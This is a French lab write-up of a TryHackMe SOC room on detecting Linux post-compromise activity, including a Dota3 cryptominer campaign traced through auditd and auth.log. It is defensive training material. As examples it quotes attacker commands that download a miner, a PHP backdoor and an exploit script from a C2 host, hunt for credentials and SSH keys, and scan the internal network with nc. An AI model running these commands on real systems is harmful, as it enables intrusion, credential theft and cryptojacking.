# Linux Threat Detection 2 — Linux Security Monitoring (TryHackMe)

**Catégorie :** Blue Team / SOC / Linux Security Monitoring  
**Date de complétion :** 10/12/2026  
**Lien :** https://tryhackme.com/room/linuxthreatdetection2  
**Parcours :** [SOC Level 1](https://tryhackme.com/path/outline/soclevel1)

---

## 🎯 Objectif de la room

Après l'accès initial étudié dans *Linux Threat Detection 1*, cette room se concentre sur ce qui se passe **juste après** : les commandes que l'attaquant exécute pour comprendre son environnement (**Discovery**), la manière dont il fait entrer ses outils (**Ingress Tool Transfer**), et l'analyse complète d'une **infection par cryptominer** (campagne **Dota3**). L'objectif est de savoir **différencier une commande légitime d'une commande malveillante** grâce au contexte (processus parent, enchaînement, objectif), et de reconstruire une chaîne d'attaque à partir d'`auditd` et de `auth.log`.

---

## 🧠 Ce que j'ai appris

### Discovery : les commandes que tout le monde utilise

Après l'accès, l'attaquant doit **comprendre où il est**. Les commandes de découverte sont **identiques à celles d'un administrateur légitime** — c'est précisément ce qui rend leur détection difficile. La room les classe par catégorie :

| Objectif | Commandes typiques |
|---|---|
| **OS et système de fichiers** | `pwd`, `ls /`, `env`, `uname -a`, `lsb_release -a`, `hostname` |
| **Utilisateurs et groupes** | `id`, `whoami`, `w`, `last`, `cat /etc/sudoers`, `cat /etc/passwd` |
| **Processus et réseau** | `ps aux`, `top`, `ip a`, `ip r`, `arp -a`, `ss -tnlp`, `netstat -tnlp` |
| **Cloud / sandbox** | `systemd-detect-virt`, `lsmod`, `uptime`, `pgrep "<edr-or-sandbox>"` |

**Signal le plus fort** : `whoami`. Les applications légitimes l'utilisent rarement ; les attaquants l'exécutent presque systématiquement en premier après une intrusion. Un SOC peut **créer une règle de détection dédiée** sur `whoami` — le taux de vrai positif est élevé.

**Découverte spécialisée** (orientée objectif) :

- **Vol d'identifiants** : `history | grep pass`, `find / -name .env`, `find /home -name id_rsa`.
- **Évaluation pour le minage** : `cat /proc/cpuinfo`, `lscpu`, `free -m`, `top`.
- **Scan réseau** : `ping <ip>`, ou une boucle `for ip in 192.168.1.{1..254}; do nc -w 1 $ip 22; done`.

**Le vrai défi** : décider si une commande vient d'un attaquant, d'un service ou d'un admin. Une commande `whoami` lancée par un serveur web est **très suspecte** ; la même commande lancée dans un script de troubleshooting est **légitime**. Le contexte (processus parent, enchaînement) est ce qui tranche.

### Ingress Tool Transfer : comment le malware arrive sur la machine

Une fois la découverte faite, l'attaquant doit faire entrer ses outils. La room identifie **trois commandes préinstallées** systématiquement abusées :

| Commande | Exemple d'usage malveillant |
|---|---|
| **`wget`** | `wget https://.../xmrig.tar.gz -O /tmp/miner.tar.gz` |
| **`curl`** | `curl --output /var/www/html/backdoor.php "https://pastebin.thm/..."` |
| **`scp` / `sftp`** | `scp kali@c2:/home/kali/exploit.sh /tmp/exploit.sh` |

**Nuance critique sur `scp`** : si l'attaquant **initie** la connexion depuis sa machine vers la victime, la commande `scp` **n'apparaît pas** dans les logs `auditd` de la victime — mais une **nouvelle session SSH** apparaît dans `auth.log`. La détection doit donc **croiser les deux sources**.

**Sources complémentaires pour l'Ingress Tool Transfer** :
- **Trafic réseau** : téléchargement depuis une IP malveillante connue, un domaine suspect (ex. `qfpkvwgq.thm`), ou un service public comme GitHub.
- **Fichiers** : nouveau fichier dans `/tmp` ou `/var/tmp`, nom suspect (`exploit`, `shell.php`, `kF1pBsY5`).
- **Antivirus / EDR** : alerte sur un fichier ou un processus malveillant connu (ex. **XMRig**).

### Campagne Dota3 : anatomie d'une infection par cryptominer

La room analyse une **attaque réelle** de type « hack and forget » : le groupe **Dota3** scanne Internet, brute-force des SSH exposés, installe un **cryptominer**, et scanne le réseau interne pour trouver de nouvelles victimes. La chaîne complète est reconstituée :

| Étape | Trace | Détail |
|---|---|---|
| **Brute-force SSH** | `auth.log` : `Failed password` en rafale puis `Accepted password` | IP source : **`45.9.148.125`** |
| **Discovery** | `auditd` : `whoami`, `last`, `egrep` sur les processus EDR | L'attaquant cherche `ds_agent`, `falcon`, `sentinel` — les EDR courants |
| **Ingress Tool Transfer** | `auditd` : `scp` ou nouvelle session SSH | Archive transférée : **`kernupd.tar.gz`** |
| **Exécution du cryptominer** | `auditd` : `nohup` | Commande : **`nohup /tmp/.apt/kernupd/kernupd`** — `nohup` permet au mineur de survivre à la fermeture de la session SSH |
| **Scan interne** | `auditd` : boucle `nc` ou `ping` | Plage scannée : **`10.10.12.1` à `10.10.12.10`** |

**Leçon défensive** : cette chaîne est **typique** des attaques automatisées à grande échelle. Chaque étape laisse une trace dans un log différent, mais c'est leur **enchaînement dans le temps** qui constitue la preuve d'une compromission active.

### Analyse de l'arbre de processus : le cœur de la méthode

`auditd` fournit les champs `pid`, `ppid`, `auid`, `comm` et `exe`. La démarche systématique est :

1. Identifier une commande suspecte via `ausearch -i -x <commande>`.
2. Lire le champ **`ppid`** (parent process ID).
3. Rechercher le parent avec `ausearch -i --pid <ppid>`.
4. Répéter jusqu'à atteindre **le processus d'origine** (service web, script, session SSH).

**Exemple de la room** : une alerte SIEM signale une rafale de commandes de découverte, la première étant `hostname` lancée par l'utilisateur `itsupport`. L'analyse `auditd` remonte au **script parent** : **`/home/itsupport/debug.sh`**. La lecture du script révèle qu'il s'agit d'un **script de troubleshooting légitime** — l'auteur est identifié par l'email **`greg@tryhackme.thm`** — et non d'une activité malveillante. La dernière commande du script est `ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%cpu`.

**Conclusion** : sans l'analyse du parent et du contenu du script, l'alerte aurait pu être qualifiée à tort comme malveillante. Le **contexte** est ce qui évite le faux positif.

---

## 🛠️ Ce que j'ai manipulé

L'ensemble des exercices a été réalisé dans le **terminal de la VM** (`thm-vm`), avec `auditd`, `ausearch` et les fichiers de logs système.

- **Discovery** :
  - `systemd-detect-virt` → environnement cloud : **`Amazon`**.
  - `ps aux` → recherche de processus EDR → chemin de l'antimalware : **`/var/lib/ultrasec/malscan`**.
  - Analyse d'une alerte `hostname` via `auditd` :
    - `ausearch -i -x hostname` → `ppid` du processus.
    - `ausearch -i --pid <ppid>` → script parent : **`/home/itsupport/debug.sh`**.
    - Lecture du script → dernière commande : **`ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%cpu`**.
    - Auteur du script : **`greg@tryhackme.thm`**.
- **Ingress Tool Transfer** :
  - `ausearch -i -x wget` → domaine de téléchargement de l'agent Elastic : **`artifacts.elastic.co`**.
  - Chemin du script `helper.sh` téléchargé : **`/var/tmp/helper.sh`**.
  - Identification du fichier le plus suspect parmi les téléchargements : **`curl`** (les autres étaient des paquets légitimes).
- **Campagne Dota3** :
  - `auth.log` → IP de brute-force SSH : **`45.9.148.125`**.
  - Commande de découverte des derniers logins : **`last`**.
  - Processus EDR recherchés avec `egrep` : **`ds_agent`, `falcon`, `sentinel`**.
  - Archive transférée via SCP : **`kernupd.tar.gz`**.
  - Ligne de commande du cryptominer : **`nohup /tmp/.apt/kernupd/kernupd`**.
  - Plage réseau scannée : **`10.10.12.1` à `10.10.12.10`**.

---

## 📌 Ce que ça m'apporte pour un SOC

- **Réflexe « contexte avant tout »** : je ne qualifie plus une commande sur son seul nom. `whoami` lancé par un serveur web est une alerte ; `whoami` dans un script de troubleshooting est bénin. Je sais **remonter l'arbre de processus** pour trancher.
- **Détection de l'Ingress Tool Transfer** : je connais les **trois commandes** (`wget`, `curl`, `scp`) et je sais que `scp` initié par l'attaquant **ne laisse pas de trace dans `auditd`** — il faut croiser avec `auth.log`. C'est une nuance opérationnelle importante.
- **Reconnaissance d'une campagne automatisée** : la chaîne **brute-force → discovery → transfert → exécution `nohup` → scan interne** est la signature des attaques « hack and forget ». Je peux la reconnaître et la documenter avec les Event IDs et les champs exacts.
- **Analyse de script et faux positifs** : je sais lire un script (`debug.sh`) pour confirmer sa légitimité, et je comprends qu'une alerte SIEM sans analyse du parent peut mener à un faux positif coûteux en temps.
- **Détection de cryptominer** : je connais les indices (archive `kernupd.tar.gz`, exécution `nohup` dans `/tmp`, processus `kernupd`, scan interne) et je sais que **XMRig** est la famille de malware à rechercher dans les alertes EDR.
- **Valeur pour un employeur** : cette room démontre que je sais **investiguer une compromission Linux post-accès** de bout en bout — de la première commande `whoami` à l'exécution du cryptominer — avec les outils natifs du SOC (`ausearch`, `auth.log`, `grep`). C'est exactement la compétence attendue pour un analyste qui traitera des alertes sur des serveurs Linux ou des instances cloud.

---

## ✅ Statut

- [x] Room terminée
- [x] Write-up publié